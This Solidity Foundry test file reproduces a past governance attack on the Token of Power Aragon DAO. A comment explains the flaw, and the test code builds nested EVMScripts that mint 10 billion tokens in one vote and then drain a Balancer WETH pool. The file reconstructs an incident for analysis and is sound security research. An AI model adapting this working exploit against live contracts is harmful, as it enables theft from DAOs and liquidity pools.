// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "../basetest.sol";
import "../interface.sol";

// @KeyInfo - Total Lost : ~944.24 WETH gross (~281 WETH / ~472K USD net)
// Attacker : https://etherscan.io/address/0xff8ef7bc455a57e5893232203052ce0232b39fa2
// Attack Contract : https://etherscan.io/address/0x25c68c44a96518294f5b47d758f98309c6729a21
// Vulnerable Contract : https://etherscan.io/address/0x3ac1856376c25a7aebbad1c2a10db63b5dbb7306 (TokenManager)
// Aragon Voting : https://etherscan.io/address/0xb501d26ba74eab601576b62617cf41042bef6865
// Balancer V1 Pool : https://etherscan.io/address/0x0fa3e014fa2e751f78e53dca766fac2223327329
// Attack Tx : https://etherscan.io/tx/0x967aa34c69b7775c718545c7f94d92e965eb5fc553c0f27f6f1a9c65c93ac156
//
// @Analysis
// Token of Power (TOP) had a fixed initial supply of 16,384 tokens governed by an Aragon DAO
// with no timelock and an uncapped TokenManager.mint() authority. After accumulating just over
// 50% of total supply (8,192.000001 TOP) in a prior transaction, the attacker invokes
// TokenManager.forward() with an EVMScript calling TokenManager.mint(attacker, 10_000_000_000e18).
// Because the voter holds >50% of the voting supply, Aragon Voting creates, passes, and executes
// the proposal atomically in one transaction. The attacker then drains the Balancer V1 TOP/WETH
// pool across repeated swapExactAmountIn() calls (capped at 50% of pool reserve per swap),
// extracting ~944.2 WETH gross (~281 WETH net after acquisition cost).

interface ITokenManager {
    function forward(
        bytes calldata _evmScript
    ) external;
    function mint(
        address _receiver,
        uint256 _amount
    ) external;
}

interface IVoting {
    function newVote(
        bytes calldata _executionScript,
        string calldata _metadata,
        bool _castVote,
        bool _executesIfDecided
    ) external returns (uint256 voteId);
    function vote(
        uint256 _voteId,
        bool _supports,
        bool _executesIfDecided
    ) external;
}

interface IBPool {
    function swapExactAmountIn(
        address tokenIn,
        uint256 tokenAmountIn,
        address tokenOut,
        uint256 minAmountOut,
        uint256 maxPrice
    ) external returns (uint256 tokenAmountOut, uint256 spotPriceAfter);
}

contract TokenOfPower_exp is BaseTestWithBalanceLog {
    address constant ATTACK_CONTRACT = 0x25c68C44A96518294f5B47D758f98309c6729A21;
    ITokenManager constant TOKEN_MANAGER = ITokenManager(0x3ac1856376C25A7AeBBAd1C2A10db63b5dbB7306);
    IBPool constant BPOOL = IBPool(0x0fa3E014fA2E751F78e53Dca766faC2223327329);

    IERC20 constant TOP = IERC20(0x0EBD5eC91680d3B0CEDbb1d5BB61851154D3eDb6);
    IERC20 constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    uint256 constant MINT_AMOUNT = 10_000_000_000e18;

    function setUp() public {
        vm.createSelectFork("mainnet", 25_279_891);
        fundingToken = address(WETH);
        vm.label(address(TOKEN_MANAGER), "TokenManager");
        vm.label(address(BPOOL), "BalancerV1_TOP_WETH");
        vm.label(address(TOP), "TOP");
        vm.label(address(WETH), "WETH");
    }

    function testExploit() public balanceLog {
        // Start from the pre-attack majority stake (8,192.000001 TOP) held by the attacker contract
        // at block 25,279,891 (immediately before the governance mint transaction).
        uint256 preAttackTop = TOP.balanceOf(ATTACK_CONTRACT);
        vm.prank(ATTACK_CONTRACT);
        TOP.transfer(address(this), preAttackTop);
        vm.roll(block.number + 1); // MiniMeToken voting snapshot reads block.number - 1

        // Build inner Aragon CALLSCRIPT calling TokenManager.mint(this, 10B TOP)
        bytes memory mintCalldata = abi.encodeCall(ITokenManager.mint, (address(this), MINT_AMOUNT));
        bytes memory mintScript =
            abi.encodePacked(bytes4(0x00000001), address(TOKEN_MANAGER), uint32(mintCalldata.length), mintCalldata);

        // Wrap in outer CALLSCRIPT calling Voting.newVote(mintScript, "", true, true)
        address voting = 0xB501d26BA74eaB601576B62617Cf41042bEf6865;
        bytes memory newVoteCalldata = abi.encodeCall(IVoting.newVote, (mintScript, "", true, true));
        bytes memory evmScript =
            abi.encodePacked(bytes4(0x00000001), voting, uint32(newVoteCalldata.length), newVoteCalldata);

        // Forward through TokenManager -> Voting (creates, votes, passes & executes atomically)
        TOKEN_MANAGER.forward(evmScript);
        IVoting(voting).vote(0, true, true);
        assertGe(TOP.balanceOf(address(this)), MINT_AMOUNT, "mint failed");

        // Drain the Balancer V1 TOP/WETH pool via repeated 50%-reserve swapExactAmountIn calls
        TOP.approve(address(BPOOL), type(uint256).max);
        uint256 remaining = TOP.balanceOf(address(this));
        while (remaining > 0 && WETH.balanceOf(address(BPOOL)) > 1) {
            uint256 maxIn = TOP.balanceOf(address(BPOOL)) / 2;
            uint256 amountIn = maxIn < remaining ? maxIn : remaining;
            if (amountIn == 0) break;
            (uint256 wethOut,) = BPOOL.swapExactAmountIn(address(TOP), amountIn, address(WETH), 0, type(uint256).max);
            remaining -= amountIn;
            if (wethOut == 0) break;
        }
    }
}
